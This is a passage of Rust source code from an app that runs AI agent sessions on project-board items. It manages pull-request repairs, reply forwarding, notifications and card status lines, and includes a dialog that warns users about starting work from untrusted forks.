        let names = named(&last.authors);
        let branch = branch.unwrap_or_default();
        if let Err(err) = self.save_any_record(&project_id, path.as_deref(), &branch, record, cx) {
            eprintln!("warning: couldn't record the reply on PR #{number}: {err}");
            return;
        }
        if let Some(Err(err)) = path.as_deref().map(clear_reply) {
            eprintln!("warning: couldn't remove {REPLY_FILE}: {err:#}");
        }
        let title = format!("Reply posted on PR #{number}");
        self.push_toast(ToastKind::Ok, title, Some(format!("It answers {names}.").into()), cx);
    }

    fn fix_forward_reply(
        &mut self,
        record: &WorktreeDispatch,
        path: &Path,
        problems: &[Problem],
        cx: &mut Context<Self>,
    ) {
        let Some(file) = read_reply(path) else {
            return;
        };
        let remind = match self.session_at(path, record.agent.as_deref(), cx) {
            SessionAt::Done(remind) => remind,
            SessionAt::Working | SessionAt::Held(_) => Remind::Nothing,
        };
        self.remind_reply(record, path, file.stamp, remind, problems, cx);
    }

    fn note_forward(
        &mut self,
        record: &WorktreeDispatch,
        path: &Path,
        note: Option<ForwardNote>,
        cx: &mut Context<Self>,
    ) {
        let bell_target = self.bell_target_at(path, record.agent.as_deref());
        let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) else {
            return;
        };
        if watch.forward_note != note {
            watch.forward_note = note.clone();
            cx.notify();
        }
        let Some(ForwardNote::Stopped(names)) = note else {
            return;
        };
        let handed_at = record.forwarded.as_ref().map(|last| last.at.clone());
        if handed_at.is_none() || watch.forward_rang == handed_at {
            return;
        }
        watch.forward_rang = handed_at;
        let detail = format!(
            "Its session stopped without a push or a reply after {} commented.",
            named(&names)
        );
        self.ring_away(
            Attention::NeedsYou,
            NotificationKind::SessionWaiting,
            format!("#{} waits for you", record.number),
            detail,
            bell_target,
            cx,
        );
    }

    fn run_repair(
        &mut self,
        place: (&str, &Path, &str),
        record: &WorktreeDispatch,
        working: &mut SessionOf,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let (project_id, path, branch) = place;
        let Some((pr, step)) = self.next_repair(record, Some(path), working, cx) else {
            self.note_repair(record, path, None, cx);
            return;
        };
        let note = match step {
            RepairStep::Nothing => None,
            RepairStep::Clear => {
                let healthy = WorktreeDispatch {
                    repair: None,
                    ..record.clone()
                };
                if let Err(err) = self.save_record(project_id, path, branch, healthy, cx) {
                    let number = record.number;
                    eprintln!("warning: couldn't forget the repairs of #{number}: {err}");
                }
                None
            }
            RepairStep::Running => {
                record.repair.as_ref().map(|r| RepairNote::Running(r.fault, r.attempts))
            }
            RepairStep::StoppedWithoutPush => {
                record.repair.as_ref().map(|r| RepairNote::Stopped(r.fault))
            }
            RepairStep::GaveUp(fault) => Some(RepairNote::GaveUp(fault.kind())),
            RepairStep::Start { fault, attempt } => {
                self.start_repair(place, record, &pr, (fault, attempt), window, cx)
            }
        };
        self.note_repair(record, path, note, cx);
    }

    fn next_repair(
        &mut self,
        record: &WorktreeDispatch,
        path: Option<&Path>,
        working: &mut SessionOf,
        cx: &App,
    ) -> Option<(PullRequest, RepairStep)> {
        let watch = self.board.dispatch.watches.get(&record.item_id)?;
        let reported = record.pull_request.is_some() || watch.reported.is_some();
        let pr = watch.pull_request.clone().filter(|_| reported)?;
        let repair = record.repair.as_ref();
        if repair.is_none() && fault(&pr).is_none() {
            return Some((pr, RepairStep::Nothing));
        }
        let role = self.item_role(&record.board_url, &record.item_id);
        let working = path.is_some_and(|path| self.is_working(path, cx, working));
        let forward_open = record.forwarded.as_ref().is_some_and(|last| last.is_open(&pr));
        let watch = self.board.dispatch.watches.get_mut(&record.item_id)?;
        let forward_holds = forward_open || watch.forward_note == Some(ForwardNote::FixReply);
        let turns = watch.turns;
        watch.repair_follow.look(repair.map(|r| r.started_at.clone()), working, turns);
        let active = repair.is_some_and(|r| r.head == pr.head_oid);
        let session = if forward_holds {
            HandoverSession::Busy
        } else {
            watch.repair_follow.session(working, active, watch.read_ok_at)
        };
        let step = match repair_step(&pr, repair, session, role) {
            RepairStep::Clear => {
                let read = watch.read_ok_at?;
                let first = match &watch.healthy_since {
                    Some((head, at)) if *head == pr.head_oid => *at,
                    _ => read,
                };
                watch.healthy_since = Some((pr.head_oid.clone(), first));
                if read.duration_since(first) >= HEALTHY_BEFORE_REPAIRS_RESET {
                    RepairStep::Clear
                } else {
                    RepairStep::Nothing
                }
            }
            RepairStep::Start { .. } if !watch.read_after_stop() => {
                watch.healthy_since = None;
                RepairStep::Nothing
            }
            step => {
                watch.healthy_since = None;
                step
            }
        };
        Some((pr, step))
    }

    fn start_repair(
        &mut self,
        place: (&str, &Path, &str),
        record: &WorktreeDispatch,
        pr: &PullRequest,
        (fault, attempt): (Fault, u32),
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> Option<RepairNote> {
        let (project_id, path, branch) = place;
        let waits = Some(RepairNote::Waits(fault.kind()));
        let watch = self.board.dispatch.watches.get(&record.item_id);
        let failed_at = watch.and_then(|watch| watch.repair_failed_at);
        if failed_at.is_some_and(|at| at.elapsed() < POST_RETRY) {
            return waits;
        }
        let message = repair_message(record.number);
        let Some(route) = self.handover_route(place, (record, &message), cx) else {
            return waits;
        };
        let settings = self
            .current_projects(cx)
            .project(project_id)
            .map(|project| project.dispatch.clone())
            .unwrap_or_default();
        let name = settings.repair_skill();
        let found = skill_in(path, name);
        let skill = found.as_deref().map(|path| FoundSkill { name, path });
        let Some(host) = self.host_for(&record.board_url) else {
            return waits;
        };
        let task = repair_task(&host.cli(), record, pr, &fault, skill);
        let started_at = codescope_core::time::now_iso8601();
        let mut repaired = WorktreeDispatch {
            repair: Some(Repair {
                attempts: attempt,
                fault: fault.kind(),
                started_at: started_at.clone(),
                head: pr.head_oid.clone(),
            }),
            session: route.session_or(record.session.as_deref()),
            ..record.clone()
        };
        let saved = write_task_file(path, &task)
            .map_err(|err| format!("{err:#}"))
            .and_then(|()| self.save_record(project_id, path, branch, repaired.clone(), cx));
        if let Err(message) = saved {
            if let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) {
                watch.repair_failed_at = Some(Instant::now());
            }
            let title = format!("Couldn't start the repair of #{}", record.number);
            self.log_item_error((&record.board_url, record.number), &title, &message);
            self.push_toast(ToastKind::Err, title, Some(message.into()), cx);
            return waits;
        }
        if let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) {
            let turns = watch.turns;
            watch.repair_follow.start(started_at, turns);
        }
        let reached = self.deliver(path, route, message, window, cx);
        self.note_session(place, &mut repaired, reached, cx);
        let title = format!("Repair started on #{}", record.number);
        self.push_toast(ToastKind::Ok, title, Some(fault.kind().label().into()), cx);
        Some(RepairNote::Running(fault.kind(), attempt))
    }

    fn note_repair(
        &mut self,
        record: &WorktreeDispatch,
        path: &Path,
        note: Option<RepairNote>,
        cx: &mut Context<Self>,
    ) {
        let bell_target = self.bell_target_at(path, record.agent.as_deref());
        let Some(watch) = self.board.dispatch.watches.get_mut(&record.item_id) else {
            return;
        };
        if watch.repair_note != note {
            watch.repair_note = note;
            cx.notify();
        }
        let Some(note) = note else {
            return;
        };
        let rang_for = (record.repair.as_ref().map(|r| r.started_at.clone()), note);
        if watch.repair_rang.as_ref() == Some(&rang_for) {
            return;
        }
        let Some(detail) = repair_bell(note) else {
            return;
        };
        watch.repair_rang = Some(rang_for);
        self.ring_away(
            Attention::NeedsYou,
            NotificationKind::SessionWaiting,
            format!("#{} waits for you", record.number),
            detail,
            bell_target,
            cx,
        );
    }

    /// What each card on the board at `board_url` says about dispatch, by item id.
    pub(crate) fn card_notes(&self, board_url: &str, cx: &App) -> HashMap<String, CardNote> {
        let state = &self.board.dispatch;
        let now = Instant::now();
        let viewer = self.viewer_on(board_url).map(|v| v.login.as_str());
        let records: Vec<_> = self
            .dispatch_records(cx)
            .into_iter()
            .filter(|(_, _, _, r)| r.board_url == board_url)
            .collect();
        let rounds: HashSet<RoundKey> = records.iter().map(|(_, _, _, r)| round_key(r)).collect();
        let mut notes: HashMap<String, CardNote> = records
            .into_iter()
            .map(|(_, _, branch, r)| {
                let posted = r.findings.as_ref().filter(|_| r.round == Round::Research);
                let note = match (posted.map(|p| p.outcome), branch) {
                    (Some(Outcome::DecisionPoints), _) => decision_note(
                        state.discussions.get(&r.content_id),
                        viewer,
                        state.readied.contains(&r.item_id),
                        r.kind,
                    ),
                    (Some(Outcome::Findings), _) => CardNote::new(
                        CardState::FindingsPosted,
                        "Findings posted · move it to Ready",
                        NoteTone::NeedsYou,
                    ),
                    (None, Some(branch)) => CardNote::new(
                        round_state(r.round),
                        format!("{} · {branch}", r.round.label()),
                        NoteTone::Working,
                    ),
                    (None, None) => {
                        CardNote::new(round_state(r.round), r.round.label(), NoteTone::Working)
                    }
                };
                let watched = state.watches.get(&r.item_id).and_then(|watch| {
                    let posted = r.pull_request.as_ref().or(watch.reported.as_ref());
                    match r.round {
                        Round::Research => research_note(watch).filter(|_| r.awaits_findings()),
                        Round::Implementation => pull_request_note(watch, posted, r.kind),
                        Round::Review => {
                            review_note(watch, &review_round(&r, watch), posted, r.kind)
                        }
                    }
                });
                let handover = state.watches.get(&r.item_id).and_then(handover_card);
                let cleanup = self.cleanup_card(&r);
                let parked = parked_note(self.item_role(&r.board_url, &r.item_id));
                let stalled = waiting_note(state.stalls.get(&r.item_id), now);
                let note = cleanup
                    .or(parked)
                    .or(handover)
                    .or(stalled)
                    .or(watched)
                    .unwrap_or(note);
                (r.item_id, note)
            })
            .collect();
        for key in state.posting.iter().filter(|key| rounds.contains(*key)) {
            let note = CardNote::new(
                CardState::PostingFindings,
                "Posting the findings…",
                NoteTone::Working,
            );
            notes.insert(key.0.clone(), note);
        }
        for (key, reminder) in state.reminders.iter().filter(|(key, _)| rounds.contains(*key)) {
            let text = format!("Findings incomplete: {}", reminder.problems);
            let note = CardNote::new(CardState::FindingsIncomplete, text, NoteTone::Failed);
            notes.insert(key.0.clone(), note);
        }
        for (key, (_, error)) in state.post_errors.iter().filter(|(key, _)| rounds.contains(*key)) {
            let note = CardNote::new(error.state, error.text.clone(), NoteTone::Failed);
            notes.insert(key.0.clone(), note);
        }
        for (key, by) in state.findings_held.iter().filter(|(key, _)| rounds.contains(*key)) {
            let note = held_note(CardState::FindingsWritten, "Findings written", "post them", *by);
            notes.insert(key.0.clone(), note);
        }
        for (item_id, hold) in &state.holds {
            if !hold.is_quiet() {
                let startable = state.startable.contains_key(item_id);
                notes.insert(item_id.clone(), hold_note(hold, startable));
            }
        }
        for item_id in &state.pool_waits {
            notes.insert(item_id.clone(), hold_note(&Hold::NoFreeWorktree, false));
        }
        for item_id in state.taking.keys().filter(|id| !state.starting.contains_key(*id)) {
            let text = "Taking a worktree for its repair or reply…";
            let note = CardNote::new(CardState::SettingUp, text, NoteTone::Working);
            notes.insert(item_id.clone(), note);
        }
        for (item_id, moved) in &state.moved_in_setup {
            notes.insert(item_id.clone(), moved.note());
        }
        for (item_id, failed) in &state.failed {
            notes.insert(item_id.clone(), failed_note(failed));
        }
        for (item_id, round) in &state.starting {
            let round = round.label().to_lowercase();
            let note = if state.setting_up.contains(item_id) {
                let text = format!("Setting up its worktree for {round}…");
                CardNote::new(CardState::SettingUp, text, NoteTone::Working)
            } else {
                CardNote::new(CardState::Starting, format!("Starting {round}…"), NoteTone::Working)
            };
            notes.insert(item_id.clone(), note);
        }
        notes
    }

    /// What the Decide dialog asks about `item_id`, while its decision points are known.
    pub(crate) fn decision(&self, item_id: &str, cx: &App) -> Option<Decision> {
        let (_, _, _, record) = self
            .dispatch_records(cx)
            .into_iter()
            .find(|(_, _, _, r)| r.item_id == item_id && r.round == Round::Research)?;
        let posted = record.findings.clone()?;
        let discussion = self.board.dispatch.discussions.get(&record.content_id)?;
        if posted.outcome != Outcome::DecisionPoints || discussion.points.is_empty() {
            return None;
        }
        let answered = chosen(&discussion.answers);
        let choices = discussion
            .points
            .iter()
            .map(|point| {
                answered
                    .iter()
                    .find(|(id, _)| *id == point.id)
                    .map_or(point.advice, |(_, letter)| *letter)
            })
            .collect();
        Some(Decision {
            item_id: record.item_id,
            board_url: record.board_url,
            content_id: record.content_id,
            kind: record.kind,
            number: record.number,
            repository: record.repository,
            title: record.title,
            findings_url: posted.comment_url,
            points: discussion.points.clone(),
            choices,
        })
    }

    /// Post the answer where the findings are, then move the item to Ready when asked and it is
    /// still in Needs decision, where CodeScope put it.
    pub(crate) fn send_answer(&mut self, post: AnswerPost, cx: &mut Context<Self>) {
        let ready = if post.move_to_ready {
            self.ready_target(&post.board_url, &post.item_id)
        } else {
            None
        };
        let stayed = post.move_to_ready && ready.is_none();
        let body = answer_body(&post.choices, &post.note);
        let content_id = post.content_id.clone();
        let item_id = post.item_id.clone();
        let posted_body = body.clone();
        let api = self.board_api(&post.board_url);
        cx.spawn(async move |this, cx| {
            let result = cx
                .background_spawn(async move {
                    let api = api?;
                    let url = api
                        .add_comment(&content_id, &posted_body)
                        .map_err(|err| format!("{err:#}"))?
                        .url;
                    let moved = ready.and_then(|(board, column)| {
                        api.move_item(&board, &item_id, &column)
                            .map_err(|err| format!("{err:#}"))
                            .err()
                    });
                    Ok::<_, String>((url, moved))
                })
                .await;
            let _ = this.update(cx, |this, cx| {
                this.finish_answer(post, body, stayed, result, cx);
            });
        })
        .detach();
    }

    /// The board and Ready column to move `item_id` to, while it is in Needs decision.
    fn ready_target(&self, board_url: &str, item_id: &str) -> Option<(Board, String)> {
        if self.item_role(board_url, item_id) != Some(ColumnRole::NeedsDecision) {
            return None;
        }
        self.column_target(board_url, ColumnRole::Ready)
    }

    fn finish_answer(
        &mut self,
        post: AnswerPost,
        body: String,
        stayed: bool,
        result: Result<(String, Option<String>), String>,
        cx: &mut Context<Self>,
    ) {
        let (url, move_error) = match result {
            Ok(done) => done,
            Err(message) => {
                let what = format!("Couldn't post the answer on #{}", post.number);
                self.log_item_error((&post.board_url, post.number), &what, &message);
                if let Some(dialog) = self.decide_dialog.as_mut() {
                    dialog.sending = false;
                    dialog.error = Some(format!("Couldn't post the answer: {message}"));
                }
                cx.notify();
                return;
            }
        };
        self.decide_dialog = None;
        let viewer = self.viewer_on(&post.board_url).cloned();
        let state = &mut self.board.dispatch;
        if let (Some(viewer), Some(discussion)) =
            (viewer, state.discussions.get_mut(&post.content_id))
        {
            discussion.answers.push(Answer {
                author: viewer.login.clone(),
                created_at: codescope_core::time::now_iso8601(),
                url,
                choices: post.choices.clone(),
                body,
            });
        }
        let moved = post.move_to_ready && !stayed && move_error.is_none();
        if moved {
            state.readied.insert(post.item_id.clone());
        }
        if let Some(err) = &move_error {
            let what = format!("Answer posted on #{}, but couldn't move it to Ready", post.number);
            self.log_item_error((&post.board_url, post.number), &what, err);
        }
        let title = format!("Answer posted on #{}", post.number);
        let work = work_after_research(post.kind);
        let (kind, detail) = match (&move_error, stayed, post.move_to_ready) {
            (Some(err), _, _) => (ToastKind::Err, format!("Couldn't move it to Ready: {err}")),
            (None, true, _) => (
                ToastKind::Info,
                "It isn't in Needs decision anymore, so it stays where it is.".to_string(),
            ),
            (None, false, true) => (
                ToastKind::Ok,
                format!("It moved to Ready; {work} starts at the next board read."),
            ),
            (None, false, false) => (ToastKind::Ok, format!("Move it to Ready to start {work}.")),
        };
        self.push_toast(kind, title, Some(detail.into()), cx);
        if moved {
            self.refresh_boards(cx);
        }
        cx.notify();
    }
}

fn findings_next_step(outcome: Outcome, kind: ItemKind) -> String {
    match (outcome, kind) {
        (Outcome::DecisionPoints, _) => {
            format!("Answer the decision points on the {}.", kind.noun())
        }
        (Outcome::Findings, ItemKind::PullRequest) => {
            "Move the item to Ready for a review round.".to_string()
        }
        (Outcome::Findings, ItemKind::Issue | ItemKind::Draft) => {
            "Move the item to Ready to implement it.".to_string()
        }
    }
}

/// What Ready starts after research on an item of `kind`, as a sentence names it.
pub(crate) fn work_after_research(kind: ItemKind) -> &'static str {
    match kind {
        ItemKind::PullRequest => "a review",
        ItemKind::Issue | ItemKind::Draft => "implementation",
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RepairNote {
    Running(FaultKind, u32),
    Waits(FaultKind),
    Stopped(FaultKind),
    GaveUp(FaultKind),
}

fn repair_card(note: RepairNote) -> CardNote {
    match note {
        RepairNote::Running(kind, attempt) => {
            let doing = match kind {
                FaultKind::Checks => "Repairing failed checks",
                FaultKind::Conflict => "Resolving a conflict with its base",
                FaultKind::Behind => "Catching up with its base",
            };
            let text = format!("{doing} · {attempt} of {REPAIR_ATTEMPTS}");
            CardNote::new(CardState::Repairing, text, NoteTone::Working)
        }
        RepairNote::Waits(kind) => {
            let text = format!("{} · the repair waits for its session", kind.label());
            CardNote::new(CardState::RepairWaits, text, NoteTone::Waiting)
        }
        RepairNote::Stopped(_) => CardNote::new(
            CardState::RepairStopped,
            "The repair stopped without a push · see its session",
            NoteTone::NeedsYou,
        ),
        RepairNote::GaveUp(kind) => {
            let text = format!("{} after {REPAIR_ATTEMPTS} repairs · it needs you", kind.label());
            CardNote::new(CardState::RepairGaveUp, text, NoteTone::NeedsYou)
        }
    }
}

fn repair_bell(note: RepairNote) -> Option<String> {
    match note {
        RepairNote::Stopped(_) => Some("The repair stopped without a push.".into()),
        RepairNote::GaveUp(kind) => {
            Some(format!("{} after {REPAIR_ATTEMPTS} repairs.", kind.label()))
        }
        RepairNote::Running(..) | RepairNote::Waits(_) => None,
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum ForwardNote {
    Waits(Vec<String>),
    Working(Vec<String>),
    Posting,
    FixReply,
    Stopped(Vec<String>),
}

fn named(authors: &[String]) -> String {
    let named: Vec<String> = authors.iter().map(|author| format!("@{author}")).collect();
    match named.as_slice() {
        [rest @ .., last] if !rest.is_empty() => format!("{} and {last}", rest.join(", ")),
        _ => named.concat(),
    }
}

fn forward_card(watch: &PullRequestWatch) -> Option<CardNote> {
    let commented =
        |authors: &[String], how: &str| format!("{} commented · {how}", named(authors));
    let card = match watch.forward_note.as_ref()? {
        ForwardNote::Waits(authors) => CardNote::new(
            CardState::CommentWaits,
            commented(authors, "waits for its session"),
            NoteTone::Waiting,
        ),
        ForwardNote::Working(authors) => CardNote::new(
            CardState::CommentHandedOver,
            commented(authors, "handed to its session"),
            NoteTone::Working,
        ),
        ForwardNote::Posting => match &watch.forward_post_error {
            Some((_, message)) => {
                let text = format!("Couldn't post the reply: {message}");
                CardNote::new(CardState::CouldntPostReply, text, NoteTone::Failed)
            }
            None => CardNote::new(CardState::PostingReply, "Posting the reply…", NoteTone::Working),
        },
        ForwardNote::FixReply => {
            let problems = watch.reply_reminder.as_ref().map_or("", |r| r.problems.as_str());
            let text = format!("Reply incomplete: {problems}");
            CardNote::new(CardState::ReplyIncomplete, text, NoteTone::Failed)
        }
        ForwardNote::Stopped(authors) => CardNote::new(
            CardState::CommentStopped,
            commented(authors, "its session stopped without a push or a reply"),
            NoteTone::NeedsYou,
        ),
    };
    Some(card)
}

fn handover_card(watch: &PullRequestWatch) -> Option<CardNote> {
    let forward = forward_card(watch);
    let repair = watch.repair_note.map(repair_card);
    if matches!(watch.forward_note, Some(ForwardNote::Waits(_))) {
        repair.or(forward)
    } else {
        forward.or(repair)
    }
}

/// Whether a column with `role` is one where nothing runs, such as Todo: a dispatch whose item
/// sits there gets nothing typed into its session or rung for it, but what its round wrote is
/// still posted.
fn rests(role: Option<ColumnRole>) -> bool {
    role.map(ColumnRole::kind) == Some(RoleKind::Rest)
}

/// The card line of a dispatch whose item sits in a column where nothing runs, such as Todo:
/// CodeScope moves it no more and asks nothing of the user until a person moves it again.
fn parked_note(role: Option<ColumnRole>) -> Option<CardNote> {
    let role = role.filter(|&role| rests(Some(role)))?;
    let text = format!("Moved to {} · nothing more runs until it moves again", role.label());
    Some(CardNote::new(CardState::MovedToTodo, text, NoteTone::Waiting))
}

/// The card's line while its session waits, or may be waiting, for the user.
fn waiting_note(stall: Option<&Stall>, now: Instant) -> Option<CardNote> {
    let waiting = stall?.waiting(now)?;
    let span = codescope_core::time::span(now.duration_since(waiting.since()).as_secs_f64());
    let (state, text) = match waiting {
        Waiting::Certainly(_) => (
            CardState::WaitingForAnswer,
            format!("Waiting for your answer in the tab for {span}"),
        ),
        Waiting::Maybe(_) => (
            CardState::MayBeWaiting,
            format!("May be waiting for you · nothing new for {span}"),
        ),
    };
    Some(CardNote::new(state, text, NoteTone::NeedsYou))
}

fn waiting_bell(waiting: Waiting, number: u32, title: &str) -> (String, String) {
    match waiting {
        Waiting::Certainly(_) => (
            format!("#{number} is waiting for you"),
            format!("{title}. Its session asks you something: a question or a permission prompt."),
        ),
        Waiting::Maybe(_) => (
            format!("#{number} may be waiting for you"),
            format!(
                "{title}. Nothing new in its session for 3 min: maybe a question or a permission \
                 prompt."
            ),
        ),
    }
}

/// An item a board read found waiting for a choice of the user's.
struct Choice {
    board_url: String,
    item_id: String,
    number: Option<u32>,
    title: String,
    hold: Hold,
    /// When the move into its trigger column was made.
    moved_at: String,
}

/// The choices the bell hasn't rung for yet: once per move. `rung` forgets the items no board
/// shows any more.
fn new_choices(
    rung: &mut HashMap<String, String>,
    choices: Vec<Choice>,
    on_a_board: &HashSet<String>,
) -> Vec<Choice> {
    rung.retain(|item_id, _| on_a_board.contains(item_id));
    choices
        .into_iter()
        .filter(|choice| {
            let before = rung.insert(choice.item_id.clone(), choice.moved_at.clone());
            before.as_deref() != Some(choice.moved_at.as_str())
        })
        .collect()
}

/// The bell's title and line for an item that waits for a choice of the user's.
fn choice_bell(choice: &Choice) -> (String, String) {
    let ask = match &choice.hold {
        Hold::SeveralProjects(repository) => {
            format!("Several projects have {repository} as a remote: pick the one that works on it")
        }
        Hold::FromFork => "From a fork: look at what its branch changes, then start it".into(),
        Hold::NoProject(repository) => {
            format!("No project has {repository} as a remote: clone it to start")
        }
        hold => hold.label(),
    };
    let title = match choice.number {
        Some(number) => format!("#{number} waits for you"),
        None => "An item waits for you".into(),
    };
    (title, format!("{}. {ask}.", choice.title))
}

/// The starts that wait for space on one drive.
#[derive(Debug, Clone, PartialEq, Eq)]
struct SpaceWait {
    place: String,
    /// Bytes free there.
    free: u64,
    /// The cards that wait: board URL, item id and number.
    cards: Vec<(String, String, Option<u32>)>,
}

impl SpaceWait {
    fn new(free: &FreeSpace) -> Self {
        Self {
            place: free.place.clone(),
            free: free.bytes,
            cards: Vec::new(),
        }
    }
}

/// The drives the bell hasn't rung for yet while starts wait for space on them: once, and again
/// only after a start found room there, one of the `roomy` drives.
fn new_space_waits(
    rung: &mut HashSet<String>,
    waits: BTreeMap<String, SpaceWait>,
    roomy: &HashSet<String>,
) -> Vec<SpaceWait> {
    rung.retain(|place| !roomy.contains(place));
    waits.into_values().filter(|wait| rung.insert(wait.place.clone())).collect()
}

/// The bell's title and line for the starts that wait for space on a drive, while a start needs
/// `needed_gb` GB there.
fn space_bell(wait: &SpaceWait, needed_gb: u64) -> (String, String) {
    let tags: Vec<String> =
        wait.cards.iter().filter_map(|(_, _, n)| *n).map(|n| format!("#{n}")).collect();
    let who = match tags.split_last() {
        Some((last, [])) => format!("{last} starts"),
        Some((last, rest)) => format!("{} and {last} start", rest.join(", ")),
        None => "Its round starts".to_string(),
    };
    let title = format!("Starts wait for space on {}", wait.place);
    let free = gigabytes(wait.free);
    (title, format!("{free} free, {needed_gb} GB needed. {who} once there is room."))
}

/// The card line of an item whose start failed, with *Try again*.
fn failed_note(failed: &FailedStart) -> CardNote {
    let text = format!("Couldn't start: {}", failed.line());
    CardNote {
        action: Some(CardAction::TryAgain),
        ..CardNote::new(CardState::CouldntStart, text, NoteTone::Failed)
    }
}

/// The card line of an item that waits; `startable` when Start can count its move as the user's.
fn hold_note(hold: &Hold, startable: bool) -> CardNote {
    let note = |tone| CardNote::new(hold_state(hold), hold.label(), tone);
    match hold {
        _ if startable => CardNote {
            action: Some(CardAction::StartHeldMove),
            ..note(NoteTone::Waiting)
        },
        Hold::FromFork => CardNote {
            action: Some(CardAction::StartFromFork),
            ..note(NoteTone::NeedsYou)
        },
        Hold::SeveralProjects(_) => CardNote {
            action: Some(CardAction::PickProject),
            ..note(NoteTone::NeedsYou)
        },
        Hold::NoProject(_) => CardNote {
            action: Some(CardAction::CloneAndStart),
            ..note(NoteTone::NeedsYou)
        },
        _ => note(NoteTone::Waiting),
    }
}

/// The title, warning and push line of the dialog that starts fork pull request `number`.
fn fork_warning(number: u32, head: &PullRequestHead) -> (String, String, String) {
    let from = match &head.repository {
        Some(repository) => format!("Its branch comes from {repository}."),
        None => "Its branch comes from a fork that is gone.".to_string(),
    };
    let message = format!(
        "{from} The agent works in a checkout of it, so the CLAUDE.md, skills and settings on \
         that branch steer it and can run commands on this computer. Look at what the pull \
         request changes in them first."
    );
    let reply_only = "so the round can only reply.";
    let detail = match &head.repository {
        None => format!("Its fork is gone, {reply_only}"),
        Some(_) if !head.maintainer_can_modify => {
            format!("Its author doesn't allow edits by maintainers, {reply_only}")
        }
        Some(_) if !is_plain_branch(&head.branch) => format!(
            "Its branch name has characters CodeScope doesn't put in a command, {reply_only}"
        ),
        Some(repository) => format!(
            "Its author allows edits by maintainers, so the agent can push to {} in \
             {repository}.",
            head.branch
        ),
    };
    (format!("Start #{number} from a fork?"), message, detail)
}

/// The card line of research that posted decision points: what to decide, or who answered.
fn decision_note(
    discussion: Option<&Discussion>,
    viewer: Option<&str>,
    readied: bool,
    kind: ItemKind,
) -> CardNote {
    let unanswered = || {
        let text = format!("Decision points posted · answer on the {}", kind.noun());
        CardNote::new(CardState::DecisionPointsPosted, text, NoteTone::NeedsYou)
    };
    let Some(discussion) = discussion else {
        return unanswered();
    };
    let Some(last) = discussion.answers.last() else {
        let count = discussion.points.len();
        if count == 0 {
            return unanswered();
        }
        let points = if count == 1 { "decision point" } else { "decision points" };
        return CardNote {
            state: CardState::DecisionPointsToDecide,
            text: format!("{count} {points} · decide here or on the {}", kind.noun()).into(),
            tone: NoteTone::NeedsYou,
            action: Some(CardAction::Decide),
        };
    };
    let who = if viewer.is_some_and(|v| v.eq_ignore_ascii_case(&last.author)) {
        "you".to_string()
    } else {
        format!("@{}", last.author)
    };
    let picked = chosen(&discussion.answers);
    let answered = if picked.is_empty() {
        format!("Answered by {who}")
    } else {
        format!("Answered by {who}: {}", choices_text(&picked))
    };
    if readied {
        let work = work_after_research(kind);
        let text = format!("{answered} · {work} starts");
        CardNote::new(CardState::AnsweredStarts, text, NoteTone::Working)
    } else {
        let text = format!("{answered} · move it to Ready");
        CardNote::new(CardState::AnsweredMoveToReady, text, NoteTone::NeedsYou)
    }
}

fn held_note(state: CardState, done: &str, to: &str, by: HeldBy) -> CardNote {
    let text = match by {
        HeldBy::Program => {
            format!("{done} · to {to}, quit what runs in its worktree's tab, or close the tab")
        }
        HeldBy::QuietAgent => format!(
            "{done} · its agent may not be done: to {to}, quit what runs in its tab, or close \
             the tab"
        ),
        HeldBy::StoppedSession => format!(
            "{done} · to {to}, type fg in its session's tab to resume it, or close the tab"
        ),
    };
    CardNote::new(state, text, NoteTone::Waiting)
}

fn review_note(
    watch: &PullRequestWatch,
    review: &ReviewRound,
    posted: Option<&PostedPullRequest>,
    kind: ItemKind,
) -> Option<CardNote> {
    if watch.ending_review {
        let text = "Reporting the review…";
        return Some(CardNote::new(CardState::ReportingReview, text, NoteTone::Working));
    }
    if let Some(reminder) = &watch.reply_reminder {
        let text = format!("Reply incomplete: {}", reminder.problems);
        return Some(CardNote::new(CardState::ReplyIncomplete, text, NoteTone::Failed));
    }
    if let Some((_, message)) = &watch.review_end_error {
        let text = format!("Couldn't report the review: {message}");
        return Some(CardNote::new(CardState::CouldntReportReview, text, NoteTone::Failed));
    }
    let open = watch.pull_request.as_ref().is_some_and(|pr| pr.state == PullRequestState::Open);
    if review.report_url.is_some() || !open {
        return pull_request_note(watch, posted, kind);
    }
    if let Some(by) = watch.review_held {
        return Some(held_note(CardState::ReviewAnswered, "Review answered", "report it", by));
    }
    watch.stopped_without_result().then(|| {
        CardNote::new(
            CardState::ReviewStopped,
            "Review stopped without a push or a reply · waiting for you in the tab",
            NoteTone::NeedsYou,
        )
    })
}

/// The card line of a research round that stopped without findings; `None` leaves the round's
/// own line.
fn research_note(watch: &PullRequestWatch) -> Option<CardNote> {
    let left = match watch.research_stop? {
        ResearchStop::Idle(_) => "waiting for you in the tab",
        ResearchStop::Gone(_) => "its tab is closed",
    };
    let text = format!("Research stopped without findings · {left}");
    Some(CardNote::new(CardState::ResearchStopped, text, NoteTone::NeedsYou))
}

/// The card line of a round's pull request when it or the session has something to say; `None`
/// leaves the round's own line.
fn pull_request_note(
    watch: &PullRequestWatch,
    posted: Option<&PostedPullRequest>,
    kind: ItemKind,
) -> Option<CardNote> {
    if watch.reporting {
        let text = "Reporting the pull request…";
        return Some(CardNote::new(CardState::ReportingPullRequest, text, NoteTone::Working));
    }
    if let Some((_, message)) = &watch.report_error {
        let text = format!("Couldn't report the pull request: {message}");
        return Some(CardNote::new(CardState::CouldntReportPullRequest, text, NoteTone::Failed));
    }
    if let Some((_, message)) = &watch.move_error {
        let text = format!("Couldn't move it to In review: {message}");
        return Some(CardNote::new(CardState::CouldntMoveToInReview, text, NoteTone::Failed));
    }
    let Some(pr) = &watch.pull_request else {
        if watch.waits_for_you() {
            let text = "Waiting for you in the tab";
            return Some(CardNote::new(CardState::ImplementationStopped, text, NoteTone::NeedsYou));
        }
        let unread = watch.read_ok_at.is_none();
        return posted.filter(|_| unread).map(|p| {
            let text = format!("PR #{}", p.number);
            CardNote::new(CardState::PullRequestNotReadYet, text, NoteTone::Waiting)
        });
    };
    let number = pr.number;
    Some(match (pr.state, pr.is_draft) {
        (PullRequestState::Merged, _) => {
            let text = format!("PR #{number} merged");
            CardNote::new(CardState::PullRequestMerged, text, NoteTone::Waiting)
        }
